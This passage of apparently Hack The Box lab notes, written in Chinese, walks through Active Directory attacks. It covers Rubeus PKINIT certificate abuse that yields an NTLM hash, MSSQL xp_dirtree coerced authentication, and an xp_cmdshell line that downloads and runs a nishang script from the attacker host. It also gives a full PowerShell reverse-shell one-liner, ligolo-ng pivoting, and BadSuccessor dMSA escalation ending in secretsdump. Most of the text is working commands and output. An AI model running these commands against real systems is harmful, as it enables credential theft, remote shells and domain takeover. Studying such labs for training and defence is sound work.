QBwAHQAbwBnAHIAYQBwAGgAaQBjACAAUAByAG8AdgBpAGQAZQByMIIDPwYJKoZIhvcNAQcGoIIDMDCCAywCAQAwggMlBgkqhkiG9w0BBwEwHAYKKoZIhvcNAQwBAzAOBAhcmRGmy06HEwICB9CAggL4nPwaTFUMxIJl5y9DG/C1y4v+c17pAiyqsJX2qhbsa
./Rubeus.exe asktgt /user:sflowers /certificate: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 /password:"kaada" /domain:outdated.htb /dc:DC.outdated.htb /getcredentials /show
./Rubeus.exe asktgt /user:sflowers /certificate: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 /password:"kaada" /domain:outdated.htb /dc:DC.outdated.htb /getcredentials /show

   ______        _
  (_____ \      | |
   _____) )_   _| |__  _____ _   _  ___
  |  __  /| | | |  _ \| ___ | | | |/___)
  | |  \ \| |_| | |_) ) ____| |_| |___ |
  |_|   |_|____/|____/|_____)____/(___/

  v2.2.0

[*] Action: Ask TGT

[*] Using PKINIT with etype rc4_hmac and subject: CN=sflowers
[*] Building AS-REQ (w/ PKINIT preauth) for: 'outdated.htb\sflowers'
[*] Using domain controller: 172.16.20.1:88
[+] TGT request successful!
[*] base64(ticket.kirbi):

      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

  ServiceName              :  krbtgt/outdated.htb
  ServiceRealm             :  OUTDATED.HTB
  UserName                 :  sflowers
  UserRealm                :  OUTDATED.HTB
  StartTime                :  9/3/2026 2:48:32 PM
  EndTime                  :  9/4/2026 12:48:32 AM
  RenewTill                :  9/10/2026 2:48:32 PM
  Flags                    :  name_canonicalize, pre_authent, initial, renewable, forwardable
  KeyType                  :  rc4_hmac
  Base64(key)              :  p2khw3sPqI5GwlP2gWunWg==
  ASREP (key)              :  BB59F4DAFDCF9740681D7303F9D29F0B

[*] Getting credentials using U2U

  CredentialInfo         :
    Version              : 0
    EncryptionType       : rc4_hmac
    CredentialData       :
      CredentialCount    : 1
       NTLM              : 1FCDB1F6015DCB318CC77BB2BDA14DB5(victim的哈希值)
```

## xp_dirtree “\10.10.14.157\share”如果ntlmrelay失效

```sql
换这个
SQL (QUERIER\reporting  reporting@volume)> EXEC xp_dirtree '\\10.10.14.157\share', 1, 1
subdirectory   depth   file
------------   -----   ----
SQL (QUERIER\reporting  reporting@volume)>  EXEC xp_dirtree '\\10.10.14.157\share'
subdirectory   depth
------------   -----
这个也行
```

## xp_cmdshell反弹shell(MDUT不适用，用nishang)

```gradle
┌──(root㉿kaada)-[/home/kali/Desktop]
└─# cp /usr/share/nishang/Shells/Invoke-PowerShellTcp.ps1 reverse.ps1

SQL (QUERIER\mssql-svc  dbo@master)> EXEC master..xp_cmdshell 'powershell -Exec Bypass -c "IEX(New-Object Net.WebClient).DownloadString(''http://10.10.14.157/reverse.ps1''); Invoke-PowerShellTcp -Reverse -IPAddress 10.10.14.157 -Port 4444"';
```

## powershell反弹shell

```nginx
powershell -nop -W hidden -noni -ep bypass -c "$TCPClient = New-Object Net.Sockets.TCPClient('10.10.14.157', 4444);$NetworkStream = $TCPClient.GetStream();$StreamWriter = New-Object IO.StreamWriter($NetworkStream);function WriteToStream ($String) {[byte[]]$script:Buffer = 0..$TCPClient.ReceiveBufferSize | % {0};$StreamWriter.Write($String + 'SHELL> ');$StreamWriter.Flush()}WriteToStream '';while(($BytesRead = $NetworkStream.Read($Buffer, 0, $Buffer.Length)) -gt 0) {$Command = ([text.encoding]::UTF8).GetString($Buffer, 0, $BytesRead - 1);$Output = try {Invoke-Expression $Command 2>&1 | Out-String} catch {$_ | Out-String}WriteToStream ($Output)}$StreamWriter.Close()"
```

## ligolo代理访问内网

创建并启用 TUN 接口：

```routeros
创建并启用 TUN 接口：
# 创建名为 ligolo 的 TUN 接口，并设置当前用户可操作
sudo ip tuntap add user $(whoami) mode tun ligolo
# 启用该接口
sudo ip link set ligolo up
```

**启动 Ligolo-ng Proxy**：

```nix
┌──(root㉿kaada)-[/opt/ligolo-ng/ligolo-ng_proxy_0.8.3_linux_amd64]
└─# ls
LICENSE  ligolo-ng.history  ligolo-ng.yaml  ligolo-selfcerts  proxy  README.md

┌──(root㉿kaada)-[/opt/ligolo-ng/ligolo-ng_proxy_0.8.3_linux_amd64]
└─# ./proxy -selfcert

INFO[0000] Loading configuration file ligolo-ng.yaml
WARN[0000] Using default selfcert domain 'ligolo', beware of CTI, SOC and IoC!
INFO[0000] Listening on 0.0.0.0:11601
    __    _             __
   / /   (_)___ _____  / /___        ____  ____ _
  / /   / / __ `/ __ \/ / __ \______/ __ \/ __ `/
 / /___/ / /_/ / /_/ / / /_/ /_____/ / / / /_/ /
/_____/_/\__, /\____/_/\____/     /_/ /_/\__, /
        /____/                          /____/

  Made in France ♥            by @Nicocha30!
  Version: 0.8.3

ligolo-ng »
```

默认监听 `0.0.0.0:11601`。`-selfcert` 表示使用自签名证书，测试环境下足够安全。

启动成功后，你会看到 `ligolo-ng »` 提示符，表示 Proxy 正在等待 Agent 连接。

第二步：上传并运行 Agent

1. **上传 Agent 到目标主机**：
   将 `ligolo-ng_agent_0.8.3_windows_amd64` 重命名为简洁的 `agent.exe`，然后通过你已有的文件上传方式（如 `certutil`、`Invoke-WebRequest` 等）传到目标机器上。
2. **在目标主机上执行 Agent**：
   假设你的 Kali 攻击机 IP 是 `10.10.16.69`（请用 `ip a` 确认你的 `tun0` 或 `eth0` IP），在目标主机上执行：

```routeros
*Evil-WinRM* PS C:\Users\adam.scott\Documents> .\agent.exe -connect 10.10.14.157:11601 -ignore-cert
agent.exe : time="2026-09-16T02:58:38-07:00" level=warning msg="warning, certificate validation disabled"
    + CategoryInfo          : NotSpecified: (time="2026-09-1...ation disabled":String) [], RemoteException
    + FullyQualifiedErrorId : NativeCommandError
time="2026-09-16T02:58:38-07:00" level=info msg="Connection established" addr="10.10.14.157:11601"
```

第三步：建立隧道与添加路由

回到 Kali 的 `ligolo-ng »` 提示符，执行以下命令：

1. **查看并选择 Agent 会话**：

   ```pgsql
   ligolo-ng » session
   ```

   你会看到类似 `[Agent : user@target] »` 的提示符，表示已选中该会话。
2. **查看目标主机的网络接口**：

   ```sql
   [Agent : user@target] » ifconfig
   ```

   在输出中，找到目标主机连接**内网**的网卡及其 IP 地址。例如，你可能会看到 `IPv4 Address: 172.16.241.254/24`，那么内网网段就是 `172.16.241.0/24`。记下这个网段。
3. **添加路由（关键步骤）**：
   **新开一个终端**（不要关闭 Ligolo-ng 的交互界面），在 Kali 上添加指向内网的路由：

   ```routeros
   sudo ip route add 172.16.241.0/24 dev ligolo
   ```

   将 `172.16.241.0/24` 替换为你实际发现的内网网段。这条命令告诉 Kali，所有发往该网段的流量都通过 `ligolo` 接口走。
4. **启动隧道**：
   回到 Ligolo-ng 的交互界面，执行：

   bash

   ```sql
   [Agent : user@target] » start
   ```

   看到 `Tunnel started` 之类的提示，隧道就正式建立了。

🎯 第四步：访问内网端口（直接连接）

路由和隧道建立后，**所有内网操作都不再需要 `proxychains`**。

你可以直接使用常规工具访问内网主机上的端口。例如，要扫描内网主机 `172.16.241.100` 的常用端口：

```apache
nmap -sS -Pn -p 445,3389,1433,5985 172.16.241.100
```

因为有了路由，Kali 会直接将流量通过 Ligolo 隧道发给 Agent，由 Agent 在内网发起真实连接。

如果你需要**将内网某个端口映射到 Kali 本地**（例如，内网数据库端口 1433 映射到本地 14330），可以在 Ligolo-ng 交互界面使用 `listener_add`：

bash

```sql
[Agent : user@target] » listener_add --addr 0.0.0.0:14330 --to 172.16.241.100:1433
```

之后，你就可以直接连接 Kali 的 `127.0.0.1:14330`，流量会被转发到内网主机的 1433 端口。

## **BadSuccessor**

BadSuccessor [漏洞原理](https://zhida.zhihu.com/search?content_id=258834473&content_type=Article&match_order=1&q=%E6%BC%8F%E6%B4%9E%E5%8E%9F%E7%90%86&zd_token=eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJpc3MiOiJ6aGlkYV9zZXJ2ZXIiLCJleHAiOjE3ODk2OTk4NzEsInEiOiLmvI_mtJ7ljp_nkIYiLCJ6aGlkYV9zb3VyY2UiOiJlbnRpdHkiLCJjb250ZW50X2lkIjoyNTg4MzQ0NzMsImNvbnRlbnRfdHlwZSI6IkFydGljbGUiLCJtYXRjaF9vcmRlciI6MSwiemRfdG9rZW4iOm51bGx9.DIi8vtjaoU0fVj7ATLfHPG8ubI6rSbLPlzer0eNy7N4&zhida_source=entity)

BadSuccessor 攻击利用了 dMSA 中的“msDS-ManagedAccountPrecededByLink”属性。攻击者通过篡改该属性，模拟从高权限账户（如[域管理员](https://zhida.zhihu.com/search?content_id=258834473&content_type=Article&match_order=3&q=%E5%9F%9F%E7%AE%A1%E7%90%86%E5%91%98&zd_token=eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJpc3MiOiJ6aGlkYV9zZXJ2ZXIiLCJleHAiOjE3ODk2OTk4NzEsInEiOiLln5_nrqHnkIblkZgiLCJ6aGlkYV9zb3VyY2UiOiJlbnRpdHkiLCJjb250ZW50X2lkIjoyNTg4MzQ0NzMsImNvbnRlbnRfdHlwZSI6IkFydGljbGUiLCJtYXRjaF9vcmRlciI6MywiemRfdG9rZW4iOm51bGx9.dli6oUwWnICTOTDQX6A0E8l2tSzCHWfU66O1TyV_BGY&zhida_source=entity)）到新创建的 dMSA 的“迁移”过程。此操作诱使密钥分发中心（[KDC](https://zhida.zhihu.com/search?content_id=258834473&content_type=Article&match_order=1&q=KDC&zd_token=eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJpc3MiOiJ6aGlkYV9zZXJ2ZXIiLCJleHAiOjE3ODk2OTk4NzEsInEiOiJLREMiLCJ6aGlkYV9zb3VyY2UiOiJlbnRpdHkiLCJjb250ZW50X2lkIjoyNTg4MzQ0NzMsImNvbnRlbnRfdHlwZSI6IkFydGljbGUiLCJtYXRjaF9vcmRlciI6MSwiemRfdG9rZW4iOm51bGx9.dY90__L2RdsHFFJvGGg-dVP2pItzOZ0Yh_QN65wS5kM&zhida_source=entity)）向dMSA授予目标账户的完整权限，从而实现完全模拟攻击，且无需修改现有账户或组成员关系。

利用BadSuccessor漏洞的步骤

拥有最低权限的攻击者可按以下步骤实施攻击：

- **创建dMSA**：攻击者在拥有足够权限的 OU 内创建一个委托托管服务账户（使用 New-ADServiceAccount -DelegatedManagedServiceAccount 等命令）。
- **修改关键属性**：修改 dMSA 的 msDS-ManagedAccountPrecededByLink 属性，将其指向高权限账户（如域管理员账户的 DN）。
- **以dMSA身份认证**：系统将该 dMSA 视为高权限账户的合法继承者赋予其等效权限，最终实现域管理员权限的窃取。

先后台静默执行Ligolo-ng代理127.0.0.1

```powershell
Start-Process -FilePath "C:\Users\adam.scott\Documents\agent.exe" `
  -ArgumentList '-connect','10.10.14.157:11601','-ignore-cert' `
  -WindowStyle Hidden
```

上传利用脚本

```moonscript
*Evil-WinRM* PS C:\Users\adam.scott\Documents> upload /opt/Pentest-Tools-Collection/tools/ActiveDirectory/BadSuccessor.ps1

Info: Uploading /opt/Pentest-Tools-Collection/tools/ActiveDirectory/BadSuccessor.ps1 to C:\Users\adam.scott\Documents\BadSuccessor.ps1

Data: 22292 bytes of 22292 bytes copied

Info: Upload successful!
*Evil-WinRM* PS C:\Users\adam.scott\Documents> . .\BadSuccessor.ps1
*Evil-WinRM* PS C:\Users\adam.scott\Documents>
```

```ada
*Evil-WinRM* PS C:\Users\adam.scott\Documents> . .\BadSuccessor.ps1
BadSuccessor -Mode Exploit -Domain "eighteen.htb" -Path "OU=Staff,DC=eighteen,DC=htb" -Name "kaada$" -DelegatedAdmin "adam.scott" -DelegateTarget "Administrator"
Creating dMSA at: LDAP://eighteen.htb/OU=Staff,DC=eighteen,DC=htb
0
0
0
0
Exception calling "CommitChanges" with "0" argument(s): "A device attached to the system is not functioning.
"
At C:\Users\adam.scott\Documents\BadSuccessor.ps1:231 char:9
+         $newChild.CommitChanges()
+         ~~~~~~~~~~~~~~~~~~~~~~~~~
    + CategoryInfo          : NotSpecified: (:) [], MethodInvocationException
    + FullyQualifiedErrorId : DotNetMethodException
Successfully created and configured dMSA 'kaada$'
Object adam.scott can now impersonate Administrator
```

之后请求票据（记得同步系统时间）（换了chisel

```prolog
┌──(root㉿kaada)-[/home/kali/Desktop]
└─# proxychains4 -q impacket-getST \
  -impersonate 'kaada$' \
  -dmsa -self \
  -dc-ip 10.129.40.16 \
  eighteen.htb/adam.scott:iloveyou1
Impacket v0.14.0.dev0 - Copyright Fortra, LLC and its affiliated companies

[-] CCache file is not found. Skipping...
[*] Getting TGT for user
[*] Impersonating kaada$
[*] Requesting S4U2self
[*] Current keys:
[*] EncryptionTypes.aes256_cts_hmac_sha1_96:70a2e70190ca72a553074c7f744ad1498456005a25cfbb07315e0f5fd48e9846
[*] EncryptionTypes.aes128_cts_hmac_sha1_96:d0d758f7c2e22d9bd37b98088b4a04c1
[*] EncryptionTypes.rc4_hmac:75aa98048ffa2f12b239a399e4b98e02
[*] Previous keys:
[*] EncryptionTypes.rc4_hmac:0b133be956bfaddf9cea56701affddec
[*] Saving ticket in kaada$@krbtgt_EIGHTEEN.HTB@EIGHTEEN.HTB.ccache
```

```oxygene
┌──(root㉿kaada)-[/home/kali/Desktop]
└─# export KRB5CCNAME='kaada$@krbtgt_EIGHTEEN.HTB@EIGHTEEN.HTB.ccache'

┌──(root㉿kaada)-[/home/kali/Desktop]
└─# proxychains4 -q impacket-secretsdump -k -no-pass dc01.eighteen.htb -just-dc-user Administrator
